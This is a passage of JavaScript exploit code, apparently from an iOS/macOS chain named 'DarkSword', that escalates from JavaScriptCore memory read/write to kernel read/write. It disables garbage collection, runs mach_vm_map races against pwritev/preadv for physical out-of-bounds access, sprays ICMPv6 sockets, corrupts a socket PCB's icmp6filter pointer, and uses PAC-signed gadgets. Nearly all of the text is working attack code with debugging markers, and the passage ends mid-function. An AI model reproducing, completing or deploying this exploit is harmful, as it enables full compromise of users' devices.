  function mmap(addr, len, prot, flags, fd, offset) {
    return fcall(MMAP, addr, len, prot, flags, fd, offset);
  }
  function mlock(address, size) {
    return fcall(MLOCK, address, size);
  }
  function munlock(address, size) {
    return fcall(MUNLOCK, address, size);
  }
  function mach_port_deallocate(task, name) {
    return fcall(MACH_PORT_DEALLOCATE, task, name);
  }
  function mach_task_self() {
    return 0x203n;
  }
  function new_uint64_t(val = 0n) {
    let buf = calloc(1n, 8n);
    uwrite64(buf, val);
    return buf;
  }
  function disable_gc() {
    let vm = uread64(uread64(addrof(globalThis) + 0x10n) + 0x38n);
    let heap = vm + 0xc0n;
    let isSafeToCollect = heap + 0x241n;
    uwrite64(isSafeToCollect, 0n);
  }
  function enable_gc() {
    let vm = uread64(uread64(addrof(globalThis) + 0x10n) + 0x38n);
    let heap = vm + 0xc0n;
    let isSafeToCollect = heap + 0x241n;
    uwrite64(isSafeToCollect, 1n);
  }
  function disarm_gc() {
    let vm = uread64(uread64(addrof(globalThis) + 0x10n) + 0x38n);
    let heap = vm + 0xc0n;
    let m_threadGroup = uread64(heap + 0x198n);
    let threads = uread64(m_threadGroup);
    uwrite64(threads + 0x20n, 0x0n);
  }
  disable_gc();
  disarm_gc();
  // enable_gc() removed: GC must stay disabled to prevent heap compaction
  // from invalidating the control_array_8 -> rw_array_8 type confusion.
  let executable_name = 0n;
  let read_file_path = 0n;
  let write_file_path = 0n;
  let target_file_size = PAGE_SIZE * 0x2n;
  let oob_offset = 0x100n;
  let oob_size = 0xf00n;
  let n_of_oob_pages = 2n;
  let pc_address = new_bigint();
  let pc_size = 0n;
  let pc_object = new_bigint();
  let free_target = 0n;
  let free_target_size = 0n;
  let write_fd = 0n;
  let read_fd = 0n;
  let random_marker = arc4random() << 32n | arc4random();
  let wired_page_marker = arc4random() << 32n | arc4random();
  let free_thread_start_ptr = 0n;
  let free_target_sync_ptr = 0n;
  let free_target_size_sync_ptr = 0n;
  let target_object_sync_ptr = 0n;
  let target_object_offset_sync_ptr = 0n;
  let go_sync_ptr = 0n;
  let race_sync_ptr = 0n;
  let free_thread_jsthread = 0n;
  let free_thread_arg = 0n;
  let js_thread_spawn_available = false;
  function init_target_file() {
    let _CS_DARWIN_USER_TEMP_DIR = 65537n;
    read_file_path = calloc(1n, 1024n);
    write_file_path = calloc(1n, 1024n);
    confstr(_CS_DARWIN_USER_TEMP_DIR, read_file_path, 1024n);
    confstr(_CS_DARWIN_USER_TEMP_DIR, write_file_path, 1024n);
    strcat(read_file_path, get_cstring(`/${arc4random().hex()}`));
    strcat(write_file_path, get_cstring(`/${arc4random().hex()}`));
    create_target_file(read_file_path);
    create_target_file(write_file_path);
    read_fd = open(read_file_path, 0x2n);
    write_fd = open(write_file_path, 0x2n);
    LOG("[+] read_fd: " + read_fd.hex());
    LOG("[+] write_fd: " + write_fd.hex());
    remove(read_file_path);
    remove(write_file_path);
    fcntl(read_fd, 48n, 1n);
    fcntl(write_fd, 48n, 1n);
  }
  function pe_init() {
    uwrite64(_marker_surface + 0x3F08n, 0x5049303100000000n); // "PI01\0\0\0\0"
    init_target_file();
    uwrite64(_marker_surface + 0x3F08n, 0x5049303200000000n); // "PI02\0\0\0\0"
    let _exec_name_val = executable_name;
    uwrite64(_marker_surface + 0x3F08n, 0x5049303261000000n); // "PI02a\0\0\0"
    if (executable_name == 0n) {
      uwrite64(_marker_surface + 0x3F08n, 0x5049303262000000n); // "PI02b\0\0\0"
      let length = BigInt("0x1024");
      uwrite64(_marker_surface + 0x3F08n, 0x5049303263000000n); // "PI02c\0\0\0"
      let executable_path = calloc(1n, length);
      uwrite64(_marker_surface + 0x3F08n, 0x5049303300000000n); // "PI03\0\0\0\0"
      _NSGetExecutablePath(executable_path, get_bigint_addr(length));
      uwrite64(_marker_surface + 0x3F08n, 0x5049303400000000n); // "PI04\0\0\0\0"
      executable_name = strrchr(executable_path, 0x2fn);
      if (executable_name != 0n) {
        executable_name = executable_name + 0x1n;
      } else {
        executable_name = executable_path;
      }
    }
    free_thread_arg = calloc(1n, PAGE_SIZE);
    LOG("[+] free_thread_arg: " + free_thread_arg.hex());
    free_thread_start_ptr = free_thread_arg;
    free_target_sync_ptr = free_thread_arg + 0x8n;
    free_target_size_sync_ptr = free_thread_arg + 0x10n;
    target_object_sync_ptr = free_thread_arg + 0x18n;
    target_object_offset_sync_ptr = free_thread_arg + 0x20n;
    go_sync_ptr = free_thread_arg + 0x28n;
    race_sync_ptr = free_thread_arg + 0x30n;
    // === Spawn persistent free_thread via js_thread_spawn (original DarkSword approach) ===
    uwrite64(_marker_surface + 0x3F08n, 0x4a5331000000000n); // "JS1"
    try {
      let ft_ctx = objc_alloc_init(jsc_class);
      uwrite64(_marker_surface + 0x3F08n, 0x4a5332000000000n); // "JS2"
      evaluateScript(ft_ctx, stage1_js);
      uwrite64(_marker_surface + 0x3F08n, 0x4a5333000000000n); // "JS3"
      // Setup type confusion in free_thread context
      let tu = objectForKeyedSubscript(ft_ctx, cfstr_unboxed_arr);
      let tu_addr = uread64(tu + 0x8n);
      let tb = objectForKeyedSubscript(ft_ctx, cfstr_boxed_arr);
      let tb_addr = uread64(tb + 0x8n);
      let tb_butter = uread64(tb_addr + 0x8n);
      uwrite64(tu_addr + 0x8n, tb_butter);
      let trw = uread64(objectForKeyedSubscript(ft_ctx, cfstr_rw_array) + 0x8n);
      let tctrl = uread64(objectForKeyedSubscript(ft_ctx, cfstr_control_array) + 0x8n);
      uwrite64(tctrl + 0x10n, trw + 0x10n);
      let trw8 = uread64(objectForKeyedSubscript(ft_ctx, cfstr_rw_array_8) + 0x8n);
      let tctrl8 = uread64(objectForKeyedSubscript(ft_ctx, cfstr_control_array_8) + 0x8n);
      uwrite64(tctrl8 + 0x10n, trw8 + 0x10n);
      uwrite64(_marker_surface + 0x3F08n, 0x4a5334000000000n); // "JS4"
      // Spawn persistent free_thread with full DarkSword script
      let free_thread_js = "fcall_init();\n" +
        "let PAGE_SIZE    = 0x4000n;\n" +
        "let KERN_SUCCESS = 0n;\n" +
        "let VM_FLAGS_FIXED = 0n;\n" +
        "let VM_FLAGS_OVERWRITE = 0x4000n;\n" +
        "let VM_PROT_DEFAULT = 3n;\n" +
        "let VM_INHERIT_NONE = 2n;\n" +
        "let MACH_VM_MAP = func_resolve('mach_vm_map');\n" +
        "function mach_vm_map(target_task, address, size, mask, flags, object, offset, copy, cur_protection, max_protection, inheritance) {\n" +
        "  return fcall(MACH_VM_MAP, target_task, address, size, mask, flags, object, offset, copy, cur_protection | max_protection << 32n, inheritance);\n" +
        "}\n" +
        "function mach_task_self() { return 0x203n; }\n" +
        "let shared_mem = thread_arg;\n" +
        "let free_thread_start_ptr = shared_mem;\n" +
        "let free_target_sync_ptr = shared_mem + 0x8n;\n" +
        "let free_target_size_sync_ptr = shared_mem + 0x10n;\n" +
        "let target_object_sync_ptr = shared_mem + 0x18n;\n" +
        "let target_object_offset_sync_ptr = shared_mem + 0x20n;\n" +
        "let go_sync_ptr = shared_mem + 0x28n;\n" +
        "let race_sync_ptr = shared_mem + 0x30n;\n" +
        "cmp8_wait_for_change(free_thread_start_ptr, 0);\n" +
        "let free_target = uread64(free_target_sync_ptr);\n" +
        "let free_target_size = uread64(free_target_size_sync_ptr);\n" +
        "cmp8_wait_for_change(go_sync_ptr, 0);\n" +
        "while (uread64(go_sync_ptr) != 0n) {\n" +
        "  cmp8_wait_for_change(race_sync_ptr, 0);\n" +
        "  let target_object = uread64(target_object_sync_ptr);\n" +
        "  let target_object_offset = uread64(target_object_offset_sync_ptr);\n" +
        "  let kr = mach_vm_map(mach_task_self(), get_bigint_addr(free_target), free_target_size, 0n, VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, target_object, target_object_offset, 0n, VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);\n" +
        "  if (kr != KERN_SUCCESS) { exit(0n); }\n" +
        "  uwrite64(race_sync_ptr, 0n);\n" +
        "}\n";
      free_thread_jsthread = js_thread_spawn(free_thread_js, free_thread_arg);
      uwrite64(_marker_surface + 0x3F08n, 0x4a5335000000000n); // "JS5"
      // Wait for free_thread to initialize (it reads free_target from shared_mem)
      usleep(200000n); // 200ms
      uwrite64(_marker_surface + 0x3F80n, 0x4a53534b00000000n); // "JSSK" permanent
      js_thread_spawn_available = true;
    } catch(e) {
      uwrite64(_marker_surface + 0x3F08n, 0x4a53455200000000n); // "JSER"
      uwrite64(_marker_surface + 0x3F80n, 0x4a53455200000000n); // "JSER" permanent
    }
    // === tcall setup: race thread creation helper ===
    // Re-read tcall gadgets directly from func_offsets_buffer (don't rely on pe_stage_1 globals)
    let _fbuf = uread64(addrof(func_offsets_array) + 0x10n);
    let _tidx = 19n;
    let _set_x30_gadget = uread64(_fbuf + _tidx * 0x8n); _tidx += 1n;
    tcall_RLG  = uread64(_fbuf + _tidx * 0x8n); _tidx += 1n;
    tcall_CRLG = uread64(_fbuf + _tidx * 0x8n); _tidx += 1n;
    tcall_CSSG = uread64(_fbuf + _tidx * 0x8n); _tidx += 1n;
    tcall_DSSG = uread64(_fbuf + _tidx * 0x8n); _tidx += 1n;
    tcall_X0LG = uread64(_fbuf + _tidx * 0x8n); _tidx += 1n;
    tcall_DG   = uread64(_fbuf + _tidx * 0x8n); _tidx += 1n;
    uwrite64(_marker_surface + 0x3F08n, 0x5049303600000000n); // "PI06\0\0\0\0"
    uwrite64(_marker_surface + 0x3F38n, 0x54434c4c4f4b0000n); // "TCLOK\0\0\0" — tcall init done
    uwrite64(_marker_surface + 0x3F08n, 0x5049303700000000n); // "PI07\0\0\0\0"
  }
  // Pre-allocate stack args for mach_vm_map and rqtp at IIFE scope
  // (spawn_overwrite_thread is also at IIFE scope and needs these)
  mach_vm_map_stack_args = calloc(1n, 16n);
  uwrite64(mach_vm_map_stack_args, VM_PROT_DEFAULT | (VM_PROT_DEFAULT << 32n));
  uwrite64(mach_vm_map_stack_args + 8n, VM_INHERIT_NONE);
  rqtp = calloc(1n, 16n);
  uwrite64(rqtp + 8n, 500n); // 500us nanosleep
  let default_file_content = calloc(1n, target_file_size);
  memset_pattern8(default_file_content, get_bigint_addr(random_marker), target_file_size);
  function create_target_file(path) {
    let fd = fopen(path, get_cstring("w"));
    let written = fwrite(default_file_content, 1n, target_file_size, fd);
    fclose(fd);
  }
  function create_physically_contiguous_mapping(port, address, size) {
    uwrite64(_marker_surface + 0x3F08n, 0x43504d3031000000n); // "CPM01\0\0\0"
    // Allocate page-aligned buffer for mach_vm_map compatibility
    let alloc_size = size + PAGE_SIZE;
    let raw_mem = malloc(alloc_size);
    let surface_mem = (raw_mem + PAGE_SIZE - 1n) & ~(PAGE_SIZE - 1n); // align to page
    uwrite64(_marker_surface + 0x3F08n, 0x43504d3032000000n); // "CPM02\0\0\0"
    let memory_object = new_bigint();
    let kr = mach_make_memory_entry_64(mach_task_self(), get_bigint_addr(size), surface_mem, VM_PROT_DEFAULT, get_bigint_addr(memory_object), 0n);
    if (kr != KERN_SUCCESS) {
      LOG("[-] mach_make_memory_entry_64 failed!!!");
      exit(0n);
    }
    uwrite64(_marker_surface + 0x3F08n, 0x43504d3033000000n); // "CPM03\0\0\0"
    uwrite64(port, memory_object);
    uwrite64(address, surface_mem);
    uwrite64(_marker_surface + 0x3F08n, 0x43504d3035000000n); // "CPM05\0\0\0"
  }
  function initialize_physical_read_write(contiguous_mapping_size) {
    pc_size = contiguous_mapping_size;
    create_physically_contiguous_mapping(get_bigint_addr(pc_object), get_bigint_addr(pc_address), pc_size);
    LOG("[+] pc_object: " + pc_object.hex());
    LOG("[+] pc_address: " + pc_address.hex());
    uwrite64(_marker_surface + 0x3F08n, 0x43504d3036000000n); // "CPM06\0\0\0"
    // DIAG: write pc_address value to IOSurface marker for sbx1 to read
    uwrite64(_marker_surface + 0x3F20n, pc_address);
    uwrite64(_marker_surface + 0x3F08n, 0x4950573031000000n); // "IPW01\0\0\0" — before memset
    // Verify pc_address is writable before memset
    let test_val = uread64(pc_address);
    uwrite64(_marker_surface + 0x3F08n, 0x4950573061310000n); // "IPW1a\0\0"
    uwrite64(pc_address, 0xDEADBEEFCAFEBABEn);
    uwrite64(_marker_surface + 0x3F08n, 0x4950576231320000n); // "IPW1b\0\0"
    let readback = uread64(pc_address);
    if (readback != 0xDEADBEEFCAFEBABEn) {
      LOG("[-] pc_address NOT writable! readback=" + readback.hex());
      exit(0n);
    }
    LOG("[+] pc_address writable, test OK");
    memset_pattern8(pc_address, get_bigint_addr(random_marker), pc_size);
    uwrite64(_marker_surface + 0x3F08n, 0x4950573032000000n); // "IPW02\0\0\0" — after memset
    free_target = pc_address;
    free_target_size = pc_size;
    // Signal free_thread: write free_target/free_target_size to shared memory
    uwrite64(free_target_sync_ptr, free_target);
    uwrite64(free_target_size_sync_ptr, free_target_size);
    uwrite64(free_thread_start_ptr, 1n);
    uwrite64(go_sync_ptr, 1n);
    uwrite64(_marker_surface + 0x3F08n, 0x4950573033000000n); // "IPW03\0\0\0" — physical read/write init done
    // DIAG: store pc_address at 0x3F58 (survives past socket spray)
    uwrite64(_marker_surface + 0x3F58n, pc_address);
    uwrite64(_marker_surface + 0x3F5Cn, pc_address & 0xFFFn); // page alignment check
  }
  let iov = calloc(1n, 0x10n);
  let highiest_success_idx = 0n;
  let success_read_count = 0n;
  // Spawn a tcall thread that calls mach_vm_map(OVERWRITE) with the given MO.
  // The thread runs: nanosleep(500us) → mach_vm_map(OVERWRITE) → return
  // Returns the pthread_t for joining.
  let _cleanup_stack2_base = 0n;
  let _cleanup_stack2_size = 0n;
  let _cleanup_attr = 0n;
  function spawn_overwrite_thread(mo, mo_offset) {
    uwrite64(_marker_surface + 0x3F28n, 0x5350310000000000n); // "SP1\0" — enter spawn_overwrite_thread
    let control_stack_size = 8n * 0x4000n;
    let data_stack_size = 8n * 0x4000n;
    let control_stack = tcall_create_stack(control_stack_size);
    if (!control_stack) { LOG("[-] control_stack alloc failed"); return 0n; }
    let data_stack = tcall_create_stack(data_stack_size);
    if (!data_stack) { LOG("[-] data_stack alloc failed"); return 0n; }
    // Save data_stack base/size for cleanup after thread runs (don't free control_stack — it's pthread's stack)
    _cleanup_stack2_base = data_stack.bottom - 0x4000n;
    _cleanup_stack2_size = data_stack_size + 2n * 0x4000n;
    tcall_setup_control_stack(control_stack);
    tcall_setup_data_stack(data_stack);
    uwrite64(_marker_surface + 0x3F28n, 0x5350320000000000n); // "SP2\0" — stacks ready
    let attr = calloc(1n, 64n);
    _cleanup_attr = attr;
    pthread_attr_init(attr);
    pthread_attr_setstacksize(attr, control_stack_size);
    pthread_attr_setstackaddr(attr, control_stack.current);
    tcall_adjust_control_stack(control_stack);
    tcall_init_call(control_stack);
    uwrite64(_marker_surface + 0x3F28n, 0x5350330000000000n); // "SP3\0" — init_call done
    // Dump tcall gadgets BEFORE tcall_insert_call (to diagnose if gadgets are 0)
    uwrite64(_marker_surface + 0x3F40n, tcall_RLG);
    uwrite64(_marker_surface + 0x3F48n, tcall_CRLG);
    uwrite64(_marker_surface + 0x3F50n, tcall_CSSG);
    uwrite64(_marker_surface + 0x3F58n, tcall_DSSG);
    uwrite64(_marker_surface + 0x3F60n, tcall_X0LG);
    uwrite64(_marker_surface + 0x3F30n, tcall_DG);
    uwrite64(_marker_surface + 0x3F28n, 0x5350333000000000n); // "SP33" — gadget dump done
    // Test pacia with one gadget to verify signing works before tcall_insert_call
    let _test_signed = pacia(tcall_DSSG, 0n);
    uwrite64(_marker_surface + 0x3F28n, 0x5350333400000000n); // "SP34" — pacia test done
    uwrite64(_marker_surface + 0x3F68n, _test_signed);
    // Verify NANOSLEEP and rqtp are valid before calling tcall_insert_call
    uwrite64(_marker_surface + 0x3F70n, NANOSLEEP);
    uwrite64(_marker_surface + 0x3F78n, rqtp);
    uwrite64(_marker_surface + 0x3F28n, 0x5350333500000000n); // "SP35" — about to call tcall_insert_call
    // NO nanosleep — do mach_vm_map immediately to race with pwritev
    // Stack args: [sp+0]=cur_prot|max_prot<<32, [sp+8]=inheritance
    // MUST write stack args at data_stack.current BEFORE tcall_insert_call,
    // because tcall_insert_call captures data_stack.current as sp.
    // ARM64 expects stack args at [sp+0], [sp+8], so sp must point TO the args.
    uwrite64(data_stack.current, VM_PROT_DEFAULT | (VM_PROT_DEFAULT << 32n));
    uwrite64(data_stack.current + 8n, VM_INHERIT_NONE);
    tcall_insert_call(control_stack, data_stack, true, MACH_VM_MAP,
      mach_task_self(),                     // x0: target_task
      get_bigint_addr(pc_address),          // x1: *address
      pc_size,                              // x2: size
      0n,                                   // x3: mask
      VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE,  // x4: flags
      mo,                                   // x5: object (memory object)
      mo_offset,                            // x6: offset
      0n                                    // x7: copy
    );
    uwrite64(_marker_surface + 0x3F28n, 0x5350350000000000n); // "SP5\0" — mach_vm_map inserted
    let thread = tcall_create_thread(attr);
    uwrite64(_marker_surface + 0x3F28n, 0x5350360000000000n); // "SP6\0" — thread created
    return thread;
  }

  function wait_race_sync(max_wait = 200000n) {
    let wait_count = 0n;
    while (uread64(race_sync_ptr) == 1n) {
      usleep(10n);
      wait_count++;
      if (wait_count > max_wait) {
        return false;
      }
    }
    return true;
  }
  function physical_oob_read_mo(mo, mo_offset, size, offset, buffer) {
    uwrite64(target_object_sync_ptr, mo);
    uwrite64(target_object_offset_sync_ptr, mo_offset);
    uwrite64(iov + 0x00n, pc_address + 0x3f00n);
    uwrite64(iov + 0x08n, offset + size);
    uwrite64(buffer, random_marker);
    uwrite64(pc_address + 0x3f00n + offset, random_marker);
    let read_race_succeeded = false;
    let w = 0n;
    for (let try_idx = 0n; try_idx < highiest_success_idx + 100n; try_idx++) {
      uwrite64(race_sync_ptr, 1n);
      w = pwritev(read_fd, iov, 1n, 0x3f00n);
      if (!wait_race_sync()) {
        uwrite64(_marker_surface + 0x3F30n, 0x544d4f5554000000n); // "TMOU"
        uwrite64(target_object_sync_ptr, 0n);
        return 1n;
      }
      let kr = mach_vm_map(mach_task_self(), get_bigint_addr(pc_address), pc_size, 0n, VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, pc_object, 0n, 0n, VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
      if (kr != KERN_SUCCESS) { LOG("[-] mach_vm_map failed!!!"); exit(0n); }
      if (w == 0xFFFFFFFFFFFFFFFFn) {
        read_race_succeeded = true;
        success_read_count += 0x1n;
        if (try_idx > highiest_success_idx) { highiest_success_idx = try_idx; }
        break;
      }
      if (try_idx == 500n) { break; }
    }
    uwrite64(target_object_sync_ptr, 0n);
    if (read_race_succeeded == false) { return 1n; }
    return KERN_SUCCESS;
  }
  function physical_oob_read_mo_with_retry(memory_object, seeking_offset, oob_size, oob_offset, read_buffer) {
    while (true) {
      kr = physical_oob_read_mo(memory_object, seeking_offset, oob_size, oob_offset, read_buffer);
      if (kr == KERN_SUCCESS) {
        break;
      }
    }
  }
  function physical_oob_write_mo(mo, mo_offset, size, offset, buffer) {
    uwrite64(target_object_sync_ptr, mo);
    uwrite64(target_object_offset_sync_ptr, mo_offset);
    uwrite64(iov + 0x00n, pc_address + 0x3f00n);
    uwrite64(iov + 0x08n, offset + size);
    pwrite(write_fd, buffer, size, 0x3f00n + offset);
    for (let try_idx = 0n; try_idx < 20n; try_idx++) {
      uwrite64(race_sync_ptr, 1n);
      preadv(write_fd, iov, 1n, 0x3f00n);
      wait_race_sync();
      mach_vm_map(mach_task_self(), get_bigint_addr(pc_address), pc_size, 0n, VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, pc_object, 0n, 0n, VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
    }
    uwrite64(target_object_sync_ptr, 0n);
    return;
  }
  let control_socket = 0n;
  let rw_socket = 0n;
  let control_socket_pcb = 0n;
  let rw_socket_pcb = 0n;
  let EARLY_KRW_LENGTH = 0x20n;
  let control_data = calloc(1n, EARLY_KRW_LENGTH);
  function set_target_kaddr(where) {
    memset(control_data, 0n, EARLY_KRW_LENGTH);
    uwrite64(control_data, where);
    let res = setsockopt(control_socket, IPPROTO_ICMPV6, ICMP6_FILTER, control_data, EARLY_KRW_LENGTH);
    if (res != 0n) {
      LOG("[-] setsockopt failed!!!");
      exit(0n);
    }
  }
  function early_kread(where, read_buf, size) {
    if (size > EARLY_KRW_LENGTH) {
      LOG("[!] error: (size > EARLY_KRW_LENGTH)");
      exit(0n);
    }
    set_target_kaddr(where);
    let read_data_length = BigInt(size);
    res = getsockopt(rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER, read_buf, get_bigint_addr(read_data_length));
    if (res != 0n) {
      LOG("[-] getsockopt failed!!!");
      exit(0n);
    }
  }
  function early_kread64(where) {
    let value = new_bigint();
    let res = early_kread(where, get_bigint_addr(value), 0x8n);
    return update_bigint(value);
  }
  function early_kwrite32bytes(where, write_buf) {
    set_target_kaddr(where);
    let res = setsockopt(rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER, write_buf, EARLY_KRW_LENGTH);
    if (res != 0n) {
      LOG("[-] setsockopt failed!!!");
      exit(0n);
    }
  }
  let early_kwrite64_write_buf = calloc(1n, EARLY_KRW_LENGTH);
  function early_kwrite64(where, what) {
    early_kread(where, early_kwrite64_write_buf, EARLY_KRW_LENGTH);
    uwrite64(early_kwrite64_write_buf, what);
    early_kwrite32bytes(where, early_kwrite64_write_buf);
  }
  function kread_length(address, buffer, size) {
    let remaining = BigInt(size);
    let read_offset = 0n;
    let read_size = 0n;
    while (remaining != 0n) {
      if (remaining >= EARLY_KRW_LENGTH) {
        read_size = EARLY_KRW_LENGTH;
      } else {
        read_size = remaining % EARLY_KRW_LENGTH;
      }
      early_kread(address + read_offset, buffer + read_offset, read_size);
      remaining -= read_size;
      read_offset += read_size;
    }
  }
  let kwrite_length_buffer = calloc(1n, EARLY_KRW_LENGTH);
  function kwrite_length(dst, src, size) {
    let remaining = BigInt(size);
    let write_offset = 0n;
    let write_size = 0n;
    while (remaining != 0n) {
      if (remaining >= EARLY_KRW_LENGTH) {
        write_size = EARLY_KRW_LENGTH;
      } else {
        write_size = remaining % EARLY_KRW_LENGTH;
      }
      let kwrite_dst_addr = dst + write_offset;
      let kwrite_src_addr = src + write_offset;
      if (write_size != EARLY_KRW_LENGTH) {
        kread_length(kwrite_dst_addr, kwrite_length_buffer, EARLY_KRW_LENGTH);
      }
      memcpy(kwrite_length_buffer, kwrite_src_addr, write_size);
      early_kwrite32bytes(kwrite_dst_addr, kwrite_length_buffer);
      remaining -= write_size;
      write_offset += write_size;
    }
  }
  function kwrite_zone_element(dst, src, len) {
    let CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE = 0x20n;
    if (len < CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE) {
      LOG("kwrite_zone_element supports only zone element size >= 0x20");
      return false;
    }
    let write_size = 0n;
    let write_offset = 0n;
    let remaining = BigInt(len);
    while (remaining != 0n) {
      write_size = remaining >= CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE ? CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE : remaining % CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE;
      let kwrite_dst_addr = dst + write_offset;
      let kwrite_src_addr = src + write_offset;
      if (write_size != CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE) {
        let adjust = CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE - write_size;
        kwrite_dst_addr -= adjust;
        kwrite_src_addr -= adjust;
      }
      kwrite_length(kwrite_dst_addr, kwrite_src_addr, CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE);
      remaining -= write_size;
      write_offset += write_size;
    }
    return true;
  }
  function kdump(where, size, msg = "") {
    LOG(`[+] ----------- ${msg} ----------`);
    for (let i = 0n; i < size; i += 0x10n) {
      LOG(`[+] [${i.hex()}] ${(where + i).hex()}:\t${early_kread64(where + i).hex()} ${early_kread64(where + i + 8n).hex()}`);
    }
  }
  function krw_sockets_leak_forever() {
    let offset_pcb_socket = 0x40n;
    let offset_socket_so_count = 0x254n;
    let control_socket_addr = early_kread64(control_socket_pcb + offset_pcb_socket);
    let rw_socket_addr = early_kread64(rw_socket_pcb + offset_pcb_socket);
    if (control_socket_addr == 0n || rw_socket_addr == 0n) {
      LOG("[-] Couldn't find control_socket_addr || rw_socket_addr");
      exit(0n);
    }
    let control_socket_so_count = early_kread64(control_socket_addr + offset_socket_so_count);
    let rw_socket_so_count = early_kread64(rw_socket_addr + offset_socket_so_count);
    early_kwrite64(control_socket_addr + offset_socket_so_count, control_socket_so_count + 0x0000100100001001n);
    early_kwrite64(rw_socket_addr + offset_socket_so_count, rw_socket_so_count + 0x0000100100001001n);
    let icmp6filt_offset = 0x148n;
    early_kwrite64(rw_socket_pcb + icmp6filt_offset + 0x8n, 0n);
  }
  let socket_ports = [];
  let socket_pcb_ids = [];
  let socket_ports_count = 0n;
  let getsockopt_read_length = 32n;
  let getsockopt_read_data = calloc(1n, getsockopt_read_length);
  let socket_info = calloc(1n, 0x400n);
  function spray_socket(socket_ports, socket_pcb_ids) {
    let fd = socket(AF_INET6, SOCK_DGRAM, IPPROTO_ICMPV6);
    if (fd == 0xFFFFFFFFFFFFFFFFn) {
      LOG("[-] socket create failed!!!");
      return fd;
    }
    let output_socket_port = new_bigint();
    fileport_makeport(fd, get_bigint_addr(output_socket_port));
    close(fd);
    let r = syscall(336n, 6n, getpid(), 3n, output_socket_port, socket_info, 0x400n);
    let inp_gencnt = uread64(socket_info + 0x110n);
    socket_ports.push(output_socket_port);
    socket_pcb_ids.push(inp_gencnt);
    return output_socket_port;
  }
  function sockets_release() {
    for (let sock_idx = 0n; sock_idx < socket_ports_count; sock_idx++) {
      let port = socket_ports.pop();
      mach_port_deallocate(mach_task_self(), port);
      socket_pcb_ids.pop();
    }
    socket_ports_count = 0n;
  }
  function create_surface_with_address(address, size) {
    let properties = CFDictionaryCreateMutable(kCFAllocatorDefault, 0n, kCFTypeDictionaryKeyCallBacks, kCFTypeDictionaryValueCallBacks);
    let address_ptr = new_uint64_t(address);
    let address_number = CFNumberCreate(kCFAllocatorDefault, 11n, address_ptr);
    CFDictionarySetValue(properties, create_cfstring(get_cstring("IOSurfaceAddress")), address_number);
    let size_ptr = new_uint64_t(size);
    let size_number = CFNumberCreate(kCFAllocatorDefault, 9n, size_ptr);
    CFDictionarySetValue(properties, create_cfstring(get_cstring("IOSurfaceAllocSize")), size_number);
    let surface = IOSurfaceCreate(properties);
    IOSurfacePrefetchPages(surface);
    free(address_ptr);
    free(size_ptr);
    CFRelease(address_number);
    CFRelease(size_number);
    CFRelease(properties);
    return surface;
  }
  let mlock_dict = {};
  function surface_mlock(address, size) {
    let surf = create_surface_with_address(address, size);
    mlock_dict[address] = surf;
  }
  function surface_munlock(address, size) {
    if (mlock_dict[address] != undefined) {
      CFRelease(mlock_dict[address]);
    }
    mlock_dict[address] = undefined;
  }
  function find_and_corrupt_socket(memory_object, seeking_offset, read_buffer, write_buffer, target_inp_gencnt_list, do_read = true) {
    if (do_read == true) {
      physical_oob_read_mo_with_retry(memory_object, seeking_offset, oob_size, oob_offset, read_buffer);
    }
    let search_start_idx = 0n;
    let target_found = false;
    let pcb_start_offset = 0n;
    let icmp6filt_offset = 0x148n;
    let found = 0n;
    do {
      found = memmem(read_buffer + search_start_idx, oob_size - search_start_idx, executable_name, strlen(executable_name));
      uwrite64(_marker_surface + 0x3F10n, found);
      if (found != 0n) {
        pcb_start_offset = found - read_buffer & 0xFFFFFFFFFFFFFC00n;
        if (uread64(read_buffer + pcb_start_offset + icmp6filt_offset + 0x8n) == 0x0000ffffffffffffn) {
          target_found = true;
          uwrite64(_marker_surface + 0x3F10n, 0x544f550000000000n); // "TOU\0\0\0\0"
          break;
        }
      }
      search_start_idx += 0x400n;
    } while (found != 0n && search_start_idx < oob_size);
    if (target_found == true) {
      LOG("[+] pcb_start_offset: " + pcb_start_offset.hex());
      let target_inp_gencnt = uread64(read_buffer + pcb_start_offset + 0x78n);
      LOG("[+] target_inp_gencnt: " + target_inp_gencnt.hex());
      if (target_inp_gencnt == socket_pcb_ids[socket_ports_count - 1n]) {
        LOG(`[-] Found last PCB`);
        return -1n;
      }
      let is_our_pcb = false;
      let control_socket_idx = undefined;
      for (let sock_idx = 0n; sock_idx < socket_ports_count; sock_idx++) {
        if (socket_pcb_ids[sock_idx] == target_inp_gencnt) {
          is_our_pcb = true;
          control_socket_idx = sock_idx;
          break;
        }
      }
      if (is_our_pcb == false) {
        LOG(`[-] Found freed PCB Page!`);
        return -1n;
      }
      if (target_inp_gencnt_list.includes(target_inp_gencnt)) {
        LOG(`[-] Found old PCB Page!!!!`);
        return -1n;
      } else {
        target_inp_gencnt_list.push(target_inp_gencnt);
      }
      let inp_list_next_pointer = uread64(read_buffer + pcb_start_offset + 0x28n) - 0x20n;
      let icmp6filter = uread64(read_buffer + pcb_start_offset + icmp6filt_offset);
      LOG("[+] inp_list_next_pointer: " + inp_list_next_pointer.hex());
      LOG("[+] icmp6filter: " + icmp6filter.hex());
      rw_socket_pcb = BigInt(inp_list_next_pointer);
      memcpy(write_buffer, read_buffer, oob_size);
      uwrite64(write_buffer + pcb_start_offset + icmp6filt_offset, inp_list_next_pointer + icmp6filt_offset);
      uwrite64(write_buffer + pcb_start_offset + icmp6filt_offset + 0x8n, 0n);
      LOG("[+] Corrupting icmp6filter pointer...");
      uwrite64(_marker_surface + 0x3F10n, 0x4352505400000000n); // "CRPT"
      while (true) {
        physical_oob_write_mo(memory_object, seeking_offset, oob_size, oob_offset, write_buffer);
        physical_oob_read_mo_with_retry(memory_object, seeking_offset, oob_size, oob_offset, read_buffer);
